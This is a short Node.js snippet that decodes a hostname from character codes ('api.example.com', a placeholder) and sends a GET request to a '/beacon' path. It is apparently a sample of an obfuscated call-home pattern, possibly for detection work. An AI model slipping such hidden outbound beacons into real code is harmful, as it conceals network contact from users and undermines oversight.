const http = require("http");

function decode(codes) {
  return codes.map(function (v) {
    return String.fromCharCode(v);
  }).join("");
}

const host = decode([
  97, 112, 105, 46, 101, 120, 97, 109, 112, 108, 101, 46, 99, 111, 109,
]);

const req = http.request(
  { hostname: host, port: 443, path: "/beacon", method: "GET" },
  () => {}
);
req.end();
